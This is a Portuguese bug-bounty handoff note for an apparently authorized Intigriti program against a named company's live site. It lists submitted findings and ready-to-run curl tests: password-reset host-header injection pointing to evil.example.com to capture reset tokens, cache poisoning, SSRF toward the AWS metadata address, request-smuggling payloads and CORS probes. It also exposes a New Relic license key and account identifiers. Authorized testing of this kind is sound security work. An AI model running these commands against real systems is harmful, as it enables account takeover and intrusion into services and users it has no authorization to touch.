# SimScale — Session Handoff — Param Miner Vectors
> **Próxima sessão:** Investigação de headers identificados pelo Param Miner
> **Programa:** SimScale — Intigriti (Public, Tier 2)
> **Data:** 2026-03-14 — atualizado com recon superficial (WAF bypass confirmado)

---

## Contexto das Sessões Anteriores

```
SIM-2026-001  ✅ Submetido   Auth Bypass via Cookie Injection         CRITICAL 9.1
SIM-2026-002  ✅ Submetido   IDOR Cross-Account (P1+P2+P3)            HIGH     8.1
SIM-2026-003  ✅ Submetido   CSRF via Cookie Fallback (201 confirmed)  HIGH     8.0
SIM-2026-004  ✅ Submetido   WADL Information Disclosure              LOW
```

---

## 🚨 NOVO — Recon Superficial 2026-03-14 (WAF Bypass Confirmado)

Testes executados ao final da sessão CSRF revelaram resultado crítico:

```
X-Forwarded-Host: evil.example.com  → 403  ✅ CloudFront WAF bloqueou
X-Forwarded-Host: www.simscale.com  → 200 Hit from cloudfront (baseline)
X-Host: evil.example.com            → 200  🔴 PASSA — WAF não bloqueia
X-Forwarded-Server: evil.example.com→ 200  🔴 PASSA — WAF não bloqueia
X-HTTP-Host-Override: evil.example.com→200 🔴 PASSA — WAF não bloqueia
Forwarded: host=evil.example.com    → 200  🔴 PASSA — WAF não bloqueia
```

**Conclusão:** CloudFront tem WAF rule APENAS para `X-Forwarded-Host`.
Os 4 aliases chegam ao backend Jersey 4.0.2 sem nenhuma filtragem.

**Vetor mais crítico identificado:**
```
POST /api/v1/auth/forgot-password
X-Host: evil.example.com
→ Se backend usa X-Host para construir link no email:
  "Reset your password: https://evil.example.com/reset?token=REAL_TOKEN"
→ Vítima clica → token capturado → Account Takeover completo
```

---

## 🔴 Vetores Prioritários — Próxima Sessão

### P0 — Host Header Aliases WAF Bypass (CRITICAL/HIGH) ← NOVO, PRIORIDADE MÁXIMA
**Confirmado no recon:** `X-Host`, `X-Forwarded-Server`, `X-HTTP-Host-Override`, `Forwarded: host=` passam pelo CloudFront WAF.

**Testes decisivos — executar primeiro:**

```bash
TOKEN_A="<TOKEN_FRESCO_ACCOUNTA>"

# T1 — MAIS CRÍTICO: Password reset token hijacking
# Monitorar inbox de accountA após cada curl
for h in "X-Host" "X-Forwarded-Server" "X-HTTP-Host-Override"; do
  echo "=== $h ==="
  curl -s -X POST "https://www.simscale.com/api/v1/auth/forgot-password" \
    -H "Content-Type: application/json" \
    -H "$h: evil.example.com" \
    -d '{"email":"0xByteBound-accountA@intigriti.me"}' \
    -w "\nHTTP %{http_code}"
  sleep 2
done

# T2 — AccountActivation redirect com X-Host (WAF bypass confirmado)
curl -sv "https://www.simscale.com/AccountActivation?email=test@test.com&token=test" \
  -H "X-Host: evil.example.com" \
  2>&1 | grep -iE "location|evil|x-cache|http/"

# T3 — Cache poisoning via X-Host
# Fazer 2 requests: 1 com X-Host, 1 sem — ver se resposta foi cacheada envenenada
curl -s "https://www.simscale.com/" \
  -H "X-Host: evil.example.com" \
  -v 2>&1 | grep -iE "evil|location|x-cache|set-cookie"

# T4 — Reflection no body da API
curl -s "https://www.simscale.com/api/v1/users/user" \
  -H "Cookie: uid=165091067; authtoken=$TOKEN_A" \
  -H "X-Host: evil.example.com" \
  | python3 -m json.tool | grep -i evil

# T5 — SSRF via host aliases (metadata endpoint AWS)
curl -s -o /dev/null -w "%{http_code}\n" "https://www.simscale.com/" \
  -H "X-Host: 169.254.169.254"
```

**Impacto se T1 confirmar (email com evil.example.com):**
```
CRITICAL — Account Takeover via Host Header Injection
CVSS: 9.3 AV:N/AC:L/PR:N/UI:R/S:C/C:H/I:H/A:N
CWE-20: Improper Input Validation
Chain: Host Injection → Reset Token Leak → Full ATO
```

---

### P1 — X-Forwarded-Host (parcialmente testado)
**Status atualizado:** `X-Forwarded-Host` bloqueado pelo WAF no `/` e `/AccountActivation`.
Focar nos **aliases** (ver P0 acima) que bypassam o WAF.

**Ainda vale testar X-Forwarded-Host em:**
```bash
# Endpoints de API (sem cache, WAF pode não cobrir)
curl -s "https://www.simscale.com/api/v1/users/user" \
  -H "Cookie: uid=165091067; authtoken=$TOKEN_A" \
  -H "X-Forwarded-Host: evil.example.com" \
  | python3 -m json.tool | grep -i evil

# Endpoint de login (redirect flow)
curl -sv -X POST "https://www.simscale.com/api/v1/auth/login" \
  -H "Content-Type: application/json" \
  -H "X-Forwarded-Host: evil.example.com" \
  -d '{"username":"0xByteBound_A","password":"[REDACTED]"}' \
  2>&1 | grep -iE "location|evil|set-cookie|http/"
```

---

### P2 — Proxy-Connection (HIGH)
**Ataques possíveis:** HTTP Request Smuggling · Infrastructure Fingerprinting

**Por que é relevante:**
- CloudFront → backend HTTP/1.1 — gap clássico para CL.TE/TE.CL
- `Proxy-Connection` é aceito pelo Param Miner = proxy intermediário presente
- Chain com SIM-2026-003 CSRF: smuggling pode forçar requests autenticados

**Endpoints prioritários:**
```http
POST /api/v1/projects/{username}   ← CSRF já confirmado aqui
POST /api/v1/auth/validate
POST /api/v3/projects/{id}
```

**Payloads a testar:**
```
Proxy-Connection: keep-alive
Proxy-Connection: close
Connection: keep-alive, Transfer-Encoding
Transfer-Encoding: chunked
Transfer-Encoding: xchunked
Transfer-Encoding: chunked\x09   ← tab bypass
```

**Ferramentas:**
```bash
# Burp HTTP Request Smuggler extension (James Kettle)
# Instalar: Extender → BApp Store → HTTP Request Smuggler
# Scan: "Launch smuggle probe" no endpoint POST

# Manual CL.TE probe:
# POST com Content-Length pequeno + Transfer-Encoding: chunked body
```

**Confirmar:**
- Response time anomalo (timeout > 10s) → CL.TE confirmado
- Request seguinte retorna conteúdo do request anterior → TE.CL confirmado
- `Proxy-Connection` altera o roteamento interno?

---

### P3 — Access-Control-Request-Headers (MEDIUM)
**Ataques possíveis:** CORS Misconfiguration · Preflight Bypass

**Por que é relevante pós-CSRF:**
- SIM-2026-003 identificou que o preflight bloqueia `localhost:9000`
- Se `Access-Control-Request-Headers` injetado for refletido no `ACAO` response:
  → abre superfície para bypass do preflight
  → amplia exploitabilidade do CSRF

**Endpoints prioritários:**
```http
OPTIONS /api/v1/projects/{username}   ← WADL endpoint já mapeado
OPTIONS /api/v3/projects/{id}
OPTIONS /api/v1/users/user
OPTIONS /csm/v2/projects/{id}/cads
```

**Payloads a testar:**
```
Access-Control-Request-Headers: x-forwarded-host
Access-Control-Request-Headers: authorization
Access-Control-Request-Headers: x-custom-header, content-type
```

**Confirmar:**
- Servidor reflete o header customizado no `Access-Control-Allow-Headers`?
- Se refletido: fetch() cross-origin pode enviar headers arbitrários sem preflight bloqueio
- Chain: ACRH reflection → CORS bypass → CSRF com leitura de response (HIGH → CRITICAL)

---

### P4 — Trace-Id / Traceparent (LOW)
**Ataques possíveis:** Information Disclosure · Log Correlation · New Relic poisoning

**Por que é interessante:**
- New Relic `licenseKey=NRJS-a4c7482a04a796dc58e` já exposta (SIM-2026-001 context)
- Trace-Id customizado pode aparecer nos logs do New Relic acessíveis via API
- `Traceparent` header aceito pelo servidor (visto no Burp capture da accountB)

**Payloads a testar:**
```
Trace-Id: AAAA0000-BBBB-CCCC-DDDD-EEEEEEEEEEEE
Traceparent: 00-AAAA0000BBBB0000CCCC0000DDDD0000-EEEE0000FFFF0000-01
X-B3-TraceId: AAAA0000BBBB0000
```

**Confirmar:**
- Trace-Id customizado aparece no response (`spanId`, `traceId` nos error responses)?
- Logs acessíveis via `/api/v1/jobs` ou `/wp-json/simscale-logger/v1/logs`?
- New Relic API: `https://api.newrelic.com/v2/applications.json` com licenseKey exposta?

---

## Ordem de Execução Recomendada (ATUALIZADA)

```
1. P0 — Host alias WAF bypass  → 30 min — CRÍTICO: T1 forgot-password + monitorar email
2. P1 — X-Forwarded-Host API   → 10 min — testar em endpoints de API (sem WAF)
3. P2 — Proxy-Connection       → 30 min — Burp HTTP Request Smuggler extension
4. P3 — ACRH reflection        → 15 min — OPTIONS probe rápido
5. P4 — Trace-Id               → 10 min — informacional, rápido de testar
```

---

## Pré-requisitos

```
☐ Tokens frescos accountA e accountB (relogar no início da sessão)
☐ Burp ativo desde o login com Logger++ habilitado
☐ HTTP Request Smuggler extension instalado no Burp (para P2)
☐ Acesso ao inbox de accountA (0xByteBound-accountA@intigriti.me) para monitorar
    email de reset durante teste T1 — CRÍTICO para confirmar o vetor
☐ X-Cache: Hit confirmado — baseline já confirmado:
    curl -s -o /dev/null -w "%{http_code} %header{x-cache}" https://www.simscale.com/
    -H "X-Forwarded-Host: www.simscale.com" → "200 Hit from cloudfront" ✅
☐ IDs mapeados (já disponíveis das sessões anteriores):
    projectId A : 6881073472616211502
    projectId B : 1037605020807839417
    spaceId A   : 9d5cc967-6d76-4b04-84d6-fd19ea3775b1
    spaceId B   : 8566b274-587b-4f2f-83d0-55f008228a57
    specId B    : 8fd83747-8544-4317-819a-65e5e368884e
    cadId B     : bad8ed78-4fcf-435b-979f-54ee5e505ff5  (accountA victim CAD)
```

---

## Intigriti Reports Abertos

```
SIMSCALE-GZ6DNQY8  Auth Bypass Cookie Architecture   HIGH  3/13/2026  Em triagem
SIMSCALE-O95E6S5H  IDOR Cross-Account                HIGH  3/13/2026  Em triagem
SIMSCALE-384HWLOS  CSRF + WADL                       HIGH  3/14/2026  Em triagem
```

**Attacker Case Report** submetido em `SIMSCALE-GZ6DNQY8` (root cause).
Referências cruzadas adicionadas em `SIMSCALE-O95E6S5H` e `SIMSCALE-384HWLOS`.

---

## Vetores Pendentes das Sessões Anteriores (ainda abertos)

```
P5   validate=false engine bypass      PUT /api/v1/spec/simulation/{specId}?validate=false
P8   IDOR write ops                    PUT/DELETE /api/v3/projects/{id} cross-account
ID-1 Viewers uidExt leak               GET /api/v3/projects/{id}/viewers (projeto público)
ID-2 Jobs history cross-account        GET /api/v1/jobs?userId={uid}
ID-3 Activation token em URL           GET /AccountActivation?email=&token=
P6   /api/v0/ legacy internal:         GET /api/v0/materialgroups/internal:{id}
```

---

*Handoff preparado: 2026-03-14 — atualizado com recon WAF bypass*
*Próxima sessão: P0 Host Header Aliases — T1 forgot-password é o primeiro teste*
